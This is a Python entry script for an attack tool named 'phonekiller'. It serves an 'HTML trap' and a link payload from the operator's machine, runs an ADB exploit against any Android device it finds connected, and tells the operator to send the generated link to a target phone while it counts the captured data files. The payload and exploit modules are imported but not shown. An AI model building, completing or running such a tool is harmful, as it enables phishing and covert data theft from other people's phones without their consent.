#!/usr/bin/env python3

import os
import sys
import time
import socket
import signal
import subprocess

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from core.banner import show_dangerous_form, show_main_banner, loading_animation
from core.auth import verification_check
from core.payload_gen import PayloadGenerator
from core.server import start_server_in_thread
from core.exploit.android import AndroidExploit
from colorama import Fore, init

init(autoreset=True)

def signal_handler(sig, frame):
    print(f"\n{Fore.RED}[!] Shutting down...{Fore.WHITE}")
    sys.exit(0)

signal.signal(signal.SIGINT, signal_handler)

def main():
    show_dangerous_form()
    
    if not verification_check():
        sys.exit(1)
    
    show_main_banner()
    loading_animation("Loading exploit modules", 2)
    
    print(f"{Fore.GREEN}\n[✓] System ready{Fore.WHITE}")
    
    # Get port
    try:
        port_input = input(f"{Fore.YELLOW}[?] Enter port (default 8080): {Fore.WHITE}")
        port = int(port_input) if port_input.strip() else 8080
    except:
        port = 8080
    
    # Start server
    print(f"{Fore.BLUE}[*] Starting server...{Fore.WHITE}")
    server = start_server_in_thread(port)
    time.sleep(2)
    
    # Get IP
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(('8.8.8.8', 1))
        local_ip = s.getsockname()[0]
    except:
        local_ip = '127.0.0.1'
    finally:
        s.close()
    
    # Generate payload
    print(f"{Fore.BLUE}[*] Generating payload...{Fore.WHITE}")
    generator = PayloadGenerator()
    generator.generate_html_trap(local_ip, port)
    generator.generate_link_file(local_ip, port)
    
    # Try ADB exploit if device connected
    exploit = AndroidExploit()
    devices = exploit.find_devices()
    if devices:
        print(f"{Fore.GREEN}[+] Android device detected! Deploying...{Fore.WHITE}")
        exploit.full_exploit()
    
    # Show link
    print()
    print(f"{Fore.RED}╔{'═' * 50}╗")
    print(f"║{' ' * 10}🔗 LINK GENERATED 🔗{' ' * 12}║")
    print(f"╚{'═' * 50}╝{Fore.WHITE}")
    print()
    print(f"{Fore.CYAN}    http://{local_ip}:{port}/{Fore.WHITE}")
    print()
    
    print(f"{Fore.YELLOW}[!] Send this link to your test device{Fore.WHITE}")
    print(f"{Fore.YELLOW}[!] Data saves to output/captured/{Fore.WHITE}")
    print()
    print(f"{Fore.MAGENTA}[+] Created by: Utsav Biswas{Fore.WHITE}")
    print(f"{Fore.MAGENTA}[+] GitHub: https://github.com/utsav-404{Fore.WHITE}")
    print(f"{Fore.MAGENTA}[+] GitLab: https://gitlab.com/Utsav_dev{Fore.WHITE}")
    print()
    
    print(f"{Fore.GREEN}[*] Server running. Press Ctrl+C to stop.{Fore.WHITE}")
    
    try:
        while True:
            time.sleep(1)
            captured = len(os.listdir("output/captured/")) if os.path.exists("output/captured/") else 0
            print(f"\r{Fore.CYAN}[*] Waiting... | Captured: {captured} files{Fore.WHITE}", end="")
    except KeyboardInterrupt:
        print(f"\n{Fore.RED}[!] Stopping...{Fore.WHITE}")
        sys.exit(0)

if __name__ == "__main__":
    if os.geteuid() != 0:
        print(f"{Fore.RED}[!] Run with sudo: sudo python3 phonekiller.py{Fore.WHITE}")
        sys.exit(1)
    main()